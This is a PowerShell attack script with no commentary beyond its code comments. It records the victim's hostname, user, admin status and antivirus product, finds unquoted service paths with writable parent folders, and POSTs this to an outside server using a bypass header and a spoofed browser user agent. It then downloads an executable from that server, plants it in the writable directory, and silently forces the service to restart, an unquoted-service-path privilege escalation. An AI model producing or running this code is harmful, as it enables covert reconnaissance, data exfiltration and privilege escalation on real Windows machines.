# Grabs Hostname and Username of logged in account
$COMPUTER = $env:COMPUTERNAME
$USER = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name

# This checks to see if the signed in user is a part of the local admin group
$LocalAdminCheck = net localgroup administrators
if ($LocalAdminCheck -contains $USER) {
        $LocalPrivs = "True"
} else {
        $LocalPrivs = "False"
}

function HasWriteAccess($path) {
    try {
        $acl = Get-Acl -Path $path
    } catch {
        return $false
    }

    $userGroups = @()

    # Get current user groups
    [System.Security.Principal.WindowsIdentity]::GetCurrent().Groups | ForEach-Object {
        try {
            $ntAccount = $_.Translate([System.Security.Principal.NTAccount])
            if ($ntAccount) {
                $userGroups += $ntAccount.Value
            }
        } catch {
            # Skip if translation fails
        }
    }

    # Also add the current user name
    $userGroups += [System.Security.Principal.WindowsIdentity]::GetCurrent().Name

    foreach ($accessRule in $acl.Access) {
        if ($userGroups -contains $accessRule.IdentityReference.Value) {
            if ($accessRule.AccessControlType -eq 'Allow' -and
                ($accessRule.FileSystemRights.ToString() -match 'Write|Modify|FullControl')) {
                return $true
            }
        }
    }

    return $false
}

function GetWritableDirPriorToSpace($exePath) {
    $exePath = $exePath.Trim('"')  # Remove quotes if any
    $segments = $exePath -split '\\'

    if ($segments.Count -le 1) { return "None" }

    # Build full paths from right to left (deepest folder upward)
    # Skip the last segment if it's the exe file
    $deepestWritableDir = "None"

    for ($i = 0; $i -lt $segments.Count - 1; $i++) {
        if ($segments[$i] -match '\s') {
            $currentPath = ($segments[0..$i] -join '\')
            if (Test-Path $currentPath -PathType Container) {
                if (HasWriteAccess $currentPath) {
                    # Save it but don't return immediately; keep checking deeper paths
                    $deepestWritableDir = $currentPath
                }
            }
        }
    }

    return $deepestWritableDir
}

# Grab unquoted service file paths excluding Windows system folder and quoted paths
$UnquotedServices = Get-WmiObject -Class Win32_Service -Property Name, DisplayName, PathName, StartMode |
    Where-Object {
        $_.PathName -and
        $_.PathName -notlike "C:\Windows*" -and
        $_.PathName -notlike '"*'   # Exclude quoted paths
    } |
    Select-Object Name, DisplayName, StartMode, PathName

$ServicesInfo = foreach ($service in $UnquotedServices) {
    $exeFile = "Unknown"
    $exePath = "Unknown"

    # Extract full .exe path by matching the last .exe-looking string
    $cleanPath = $service.PathName.Trim('"')

    $exeMatch = [regex]::Matches($cleanPath, '[^\s"]+\.exe', 'IgnoreCase')
    if ($exeMatch.Count -gt 0) {
        $exePath = $exeMatch[$exeMatch.Count - 1].Value  # Use the LAST match
        $exeFile = Split-Path $exePath -Leaf
    }

    [PSCustomObject]@{
        Name                   = $service.Name
        DisplayName            = $service.DisplayName
        StartMode              = $service.StartMode
        PathName               = $service.PathName
        Executable             = $exeFile
        WritableDirBeforeSpace = GetWritableDirPriorToSpace -exePath $service.PathName
    }
}

# Quick check to find AV vendor
$AV = (Get-WmiObject -Namespace "root\SecurityCenter2" -Class AntiVirusProduct).displayName

## This is the test for sending a web request with the information filled out.
foreach ($svc in $ServicesInfo) {
    $body = [ordered]@{
        Hostname                        = $COMPUTER
        Username                        = $USER
        AV                              = $AV
        Is_Local_admin                  = $LocalPrivs
        Unquoted_Service_File_Path_Service = $svc.Name
        Execution_Path                  = $svc.PathName
        Executable = $exeFile
        Writeable_Directories           = $svc.WritableDirBeforeSpace
    }

    $jsonBody = $body | ConvertTo-Json -Depth 3

    $headers =@{
        "X-Bypass" = "7mpHAdTZzdOZlKtGpp2PyYzigI6B757qzlW49"
    }

    $response = Invoke-WebRequest -Uri "http://Test.domain.com:6555/distributor" `
        -Method POST `
        -UserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36" `
        -Headers $headers `
        -ContentType "application/json" `
        -Body $jsonBody
}

## This section will be to take the response URL, download it and upload it to the appropriate directory
$responseJson = $response.Content | ConvertFrom-Json
$downloadURL = $responseJson.Payload.Executable
$filename = [System.IO.Path]::GetFileName($downloadURL)

## This part grabs the directory to write to
$originalPath = $svc.WritableDirBeforeSpace
$targetPath = Split-Path -Path $originalPath -Parent
$localPath = Join-Path -Path $targetPath -ChildPath $filename

Invoke-WebRequest -Uri $downloadURL -OutFile $localPath -Headers $headers

## This will attempt to restart the service whether the account has the privs or not
try {
    Restart-Service -Name $svc.Name -Force -ErrorAction Stop
} catch {
    # Ignore errors (e.g., permission denied) so script continues silently
}